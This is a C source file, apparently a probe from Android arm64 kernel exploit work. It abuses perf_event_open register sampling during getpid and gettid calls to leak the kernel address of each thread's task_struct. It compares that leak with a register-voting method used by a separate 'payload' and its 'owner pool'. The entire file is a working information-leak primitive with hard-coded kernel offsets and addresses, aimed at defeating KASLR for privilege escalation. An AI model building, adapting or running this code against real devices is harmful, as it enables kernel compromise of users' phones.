// Task leak probe: IP-conditioned extraction vs the old register vote.
//
// WHY THIS EXISTS
// ---------------
// perf_find_task() (payload, main.c:1806) opens a perf SW event with
// PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR, throws the IP away, ORs every
// general-purpose register into a candidate list, and then votes.  Voting is
// what hands the owner pool a STATIC or a STRANGER's task -- hence the dedup
// pass, the init_task fallback and the "pool gave the wrong task" wall.
//
// arm64 keeps `current` in SP_EL0 while in kernel mode, and the cheap syscalls
// materialise it into x0 first thing:
//
//   __arm64_sys_getpid:                (same shape for gettid / getppid)
//     +0x00 paciasp
//     +0x04 str  x30, [x18], #0x8
//     +0x08 stp  x29, x30, [sp, #-0x20]!
//     +0x0c str  x19, [sp, #0x10]
//     +0x10 mov  x29, sp
//     +0x14 mrs  x0, SP_EL0            <-- x0 = current
//     +0x18 add  x8, x0, #0x44c
//     ...
//     +0x38 ldr  x10, [x0, #0x7f0]     <-- x0 still current here
//
// So a sample whose IP lands in [+0x14, +0x70) has `current` sitting in x0.
// No vote, no heuristic: whatever x0 says IS the task that was running when the
// PMU interrupted.  __arm64_sys_getpid lives at ...7edc and ends well before
// ...8000, so `ip & 0xfff` in [0xedc, 0xf48) identifies it without needing the
// KASLR slide at all.
//
// CRITERIA (written before the run; the probe prints PASS/FAIL itself)
//   A. in-range samples exist and every one of them reports the SAME x0
//      (a single thread has a single current).
//   B. that x0 is a direct-map pointer far from init_task's linear alias
//      (> 512 MB), i.e. a slab task_struct, not a kernel static.
//   C. two different threads report DIFFERENT x0 (each thread has its own
//      task_struct) -- this is what proves we are not reading a cached value.
//   D. the old vote-based extraction, run on the same sample buffer, is either
//      empty or disagrees with x0 / is unstable across threads.
//
// Build: aarch64-linux-android35-clang (NOT -android21: Bionic rejects the
// PT_TLS alignment there).  Static so it runs from /data/local/tmp.

#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/perf_event.h>
#include <pthread.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <unistd.h>

#ifndef __NR_perf_event_open
#define __NR_perf_event_open 241
#endif

#define NPAGES 33
#define DATASZ (4096 * 32)
#define MAXCANDS 20000

/* __arm64_sys_getpid's low 12 bits; the function does not cross a page. */
#define GETPID_LO 0xef0   /* = __arm64_sys_getpid+0x14 (mrs x0, SP_EL0) */
#define GETPID_HI 0xf40   /* = +0x5c..+0x68, where current leaves x0 */
#define G_NREGS 1      /* popcount(sample_regs_intr) = 1 (x0 only) */
#define GETTID_LO 0x400   /* __arm64_sys_gettid+0x14 (mrs x0, SP_EL0) */
#define GETTID_HI 0x42c

/* task_structs sit in the slab well above init_task's linear alias; the
 * payload rejects anything within 512 MB of it for the same reason. */
#define INIT_TASK_ALIAS 0xffffff8002b7cab8ULL
#define NEAR_INIT (512ULL << 20)

struct sample {
    uint64_t ip;
    uint64_t regs[40];
    int nregs;
};

static int parse_samples(void *buf, struct sample *out, int maxout)
{
    struct perf_event_mmap_page *hdr = buf;
    uint64_t head = hdr->data_head;
    __sync_synchronize();
    char *base = (char *)buf + 4096;
    uint64_t pos = hdr->data_tail;
    int n = 0;

    while (pos < head && n < maxout) {
        if (pos + sizeof(struct perf_event_header) > head)
            break;
        struct perf_event_header *ev = (void *)(base + (pos % DATASZ));
        if (ev->size == 0 || pos + ev->size > head)
            break;
        if (ev->type == PERF_RECORD_SAMPLE) {
            char *p = (char *)ev + sizeof(*ev);
            out[n].ip = *(uint64_t *)p;
            p += 8;
            uint64_t abi = *(uint64_t *)p;
            p += 8;
            out[n].nregs = 0;
            if (getenv("TL_DUMP") && n < 3) {
                uint64_t *q = (uint64_t *)p;
                printf("  [dump] abi=%llu size=%u tail:", (unsigned long long)abi, ev->size);
                for (int k = 0; k < 6; k++)
                    printf(" %016llx", (unsigned long long)q[k]);
                printf("\n");
            }
            if (abi == 1 || abi == 2) {
                /* PERF_SAMPLE_REGS_INTR writes abi, then nr = perf_reg_nr()
                 * (the FULL register count), then ONLY the registers selected
                 * by sample_regs_intr.  Parsing `nr` values walks off the end
                 * of the record -- that is what made the first run report zero
                 * hits and then segfault. */
                for (int i = 0; i < G_NREGS; i++)
                    out[n].regs[i] = ((uint64_t *)p)[i];
                out[n].nregs = G_NREGS;
            }
            n++;
        }
        pos += ev->size;
    }
    hdr->data_tail = head;
    return n;
}

/* what the shipping payload does today: OR every register, keep direct-map
 * pointers, vote.  Kept here so the probe can show the difference. */
static uint64_t old_vote(const struct sample *s, int n, int *out_cnt)
{
    static uint64_t cands[MAXCANDS];   /* 160 KB: not on a 1 MB bionic thread stack */
    int nc = 0;
    for (int i = 0; i < n && nc < MAXCANDS; i++)
        for (int r = 0; r < s[i].nregs && nc < MAXCANDS; r++) {
            uint64_t v = s[i].regs[r] | (0x0fULL << 56);
            if (v >= 0xffffff8000000000ULL && v < 0xffffff8080000000ULL)
                cands[nc++] = v;
        }
    uint64_t best = 0;
    int best_cnt = 0;
    for (int i = 0; i < nc; i++) {
        if (cands[i] > INIT_TASK_ALIAS - NEAR_INIT &&
            cands[i] < INIT_TASK_ALIAS + NEAR_INIT)
            continue;               /* kernel image / statics */
        int c = 0;
        for (int j = 0; j < nc; j++)
            if (cands[j] == cands[i])
                c++;
        if (c > best_cnt) {
            best_cnt = c;
            best = cands[i];
        }
    }
    if (out_cnt)
        *out_cnt = best_cnt;
    return best;
}

struct result {
    uint64_t cond;        /* x0 from IP-conditioned samples */
    int cond_hits;
    int cond_distinct;
    uint64_t vote;
    int vote_cnt;
    int samples;
    int cond_votes;
    uint64_t cross;       /* same value seen through the gettid window */
    int cross_hits;
};

static void *leaker(void *arg)
{
    struct result *r = arg;
    struct perf_event_attr pe;
    memset(&pe, 0, sizeof(pe));
    pe.type = PERF_TYPE_SOFTWARE;
    pe.size = sizeof(pe);
    pe.config = PERF_COUNT_SW_CPU_CLOCK;
    pe.sample_period = 500;
    pe.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
    pe.sample_regs_intr = 1ULL;   /* x0 only: 30x the records per ring */
    pe.disabled = 1;
    pe.exclude_user = 1;
    pe.exclude_hv = 1;
    pe.exclude_idle = 1;

    int fd = (int)syscall(__NR_perf_event_open, &pe, 0, -1, -1, 0);
    if (fd < 0) {
        fprintf(stderr, "perf_event_open errno=%d\n", errno);
        return NULL;
    }
    size_t msz = 4096 * NPAGES;
    void *buf = mmap(NULL, msz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (buf == MAP_FAILED) {
        fprintf(stderr, "perf mmap errno=%d\n", errno);
        close(fd);
        return NULL;
    }
    struct sample *s = calloc(MAXCANDS, sizeof(*s));
    (void)0;
    int n = 0;
    for (int round = 0; round < 40 && n < MAXCANDS; round++) {
        ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
        for (volatile int i = 0; i < 50000; i++) {
            /* alternate so BOTH windows get real hits: the gettid value is the
             * independent cross-check for the getpid value. */
            if (i & 1)
                syscall(__NR_gettid);
            else
                syscall(__NR_getpid);
        }
        ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
        n += parse_samples(buf, s + n, MAXCANDS - n);
    }
    r->samples = n;
    if (getenv("TL_HIST")) {
        unsigned cnt[4096];
        memset(cnt, 0, sizeof(cnt));
        for (int i = 0; i < n; i++)
            cnt[s[i].ip & 0xfff]++;
        printf("  [hist] top page offsets:");
        for (int k = 0; k < 8; k++) {
            int best = 0;
            for (int j = 0; j < 4096; j++)
                if (cnt[j] > cnt[best]) best = j;
            if (!cnt[best]) break;
            printf(" %03x:%d", best, cnt[best]);
            cnt[best] = 0;
        }
        printf("\n");
    }

    /* Vote among IN-WINDOW x0 values.  A window of 80 bytes can be hit by an
     * unrelated function that happens to share the page offset, so a single hit
     * is not evidence; the true current dominates once hits are counted. */
    uint64_t vals[512];
    int hits = 0, cross = 0;
    uint64_t cross_val = 0;
    for (int i = 0; i < n; i++) {
        uint64_t lo = s[i].ip & 0xfffULL;
        int inpid = (lo >= GETPID_LO && lo < GETPID_HI);
        int intid = (lo >= GETTID_LO && lo < GETTID_HI);
        if (!inpid && !intid)
            continue;
        if (s[i].nregs < 1)
            continue;
        uint64_t x0 = s[i].regs[0] | (0x0fULL << 56);
        if (getenv("TL_RAW")) {
            static int shown;
            if (shown < 12) {
                printf("  [raw] ip=%llx lo=%03llx x0=%016llx\n",
                       (unsigned long long)s[i].ip, (unsigned long long)lo,
                       (unsigned long long)x0);
                shown++;
            }
            continue;
        }
        if (x0 < 0xffffff8000000000ULL || x0 >= 0xffffff8080000000ULL)
            continue;
        if (intid) {
            cross++;
            cross_val = x0;
            continue;
        }
        if (hits < 512)
            vals[hits++] = x0;
    }
    uint64_t best = 0;
    int best_cnt = 0, distinct = 0;
    for (int i = 0; i < hits; i++) {
        int c = 0;
        for (int j = 0; j < hits; j++)
            if (vals[j] == vals[i])
                c++;
        if (c > best_cnt) { best_cnt = c; best = vals[i]; }
    }
    for (int i = 0; i < hits; i++) {
        int seen = 0;
        for (int j = 0; j < i; j++)
            if (vals[j] == vals[i]) { seen = 1; break; }
        if (!seen) distinct++;
    }
    r->cond = best;
    r->cond_hits = hits;
    r->cond_distinct = distinct;
    r->cross = cross_val;
    r->cross_hits = cross;
    r->cond_votes = best_cnt;
    r->vote = old_vote(s, n, &r->vote_cnt);

    free(s);
    munmap(buf, msz);
    close(fd);
    return NULL;
}

static void report(const char *name, const struct result *r)
{
    printf("%-9s samples=%-6d hits=%-4d x0=%016llx (%-4d/%d hits, %d distinct) "
           "cross=%-2d:%016llx | vote=%016llx\n",
           name, r->samples, r->cond_hits, (unsigned long long)r->cond,
           r->cond_votes, r->cond_hits, r->cond_distinct, r->cross_hits,
           (unsigned long long)r->cross, (unsigned long long)r->vote);
}

/* Criterion C needs DIFFERENT tasks, so each measurement must come from its own
 * thread: every pthread gets its own task_struct, and that is exactly what the
 * owner pool needs one per walk. */
static void *thread_entry(void *arg)
{
    struct result *r = arg;
    leaker(r);
    return NULL;
}

int main(void)
{
    struct result a, b, c;
    pthread_t th;

    setvbuf(stdout, NULL, _IONBF, 0);
    printf("[tp] getpid cond range: ip&0xfff in [0x%x,0x%x)\n", GETPID_LO,
           GETPID_HI);

    memset(&a, 0, sizeof(a));
    leaker(&a);                     /* main thread */
    report("main", &a);

    memset(&b, 0, sizeof(b));
    if (pthread_create(&th, NULL, thread_entry, &b) == 0)
        pthread_join(th, NULL);
    report("thread-2", &b);

    memset(&c, 0, sizeof(c));
    if (pthread_create(&th, NULL, thread_entry, &c) == 0)
        pthread_join(th, NULL);
    report("thread-3", &c);

    /* VERDICT, printed by the probe so the run cannot be over-read later. */
    int ok_a = a.cond_hits > 0 && a.cond_distinct == 1;
    int ok_b = a.cond != 0 && a.cond > INIT_TASK_ALIAS + NEAR_INIT;
    int ok_c = b.cond != 0 && c.cond != 0 && a.cond != b.cond && b.cond != c.cond;
    printf("\n[verdict] A(single thread => one x0)      : %s\n",
           ok_a ? "PASS" : "FAIL");
    printf("[verdict] B(x0 is a slab task, not static): %s\n",
           ok_b ? "PASS" : "FAIL");
    printf("[verdict] C(threads => distinct tasks)    : %s\n",
           ok_c ? "PASS" : "FAIL");
    printf("[verdict] old vote agrees with cond       : %s\n",
           (a.vote == a.cond && a.cond != 0) ? "yes" : "NO");
    return (ok_a && ok_b && ok_c) ? 0 : 1;
}
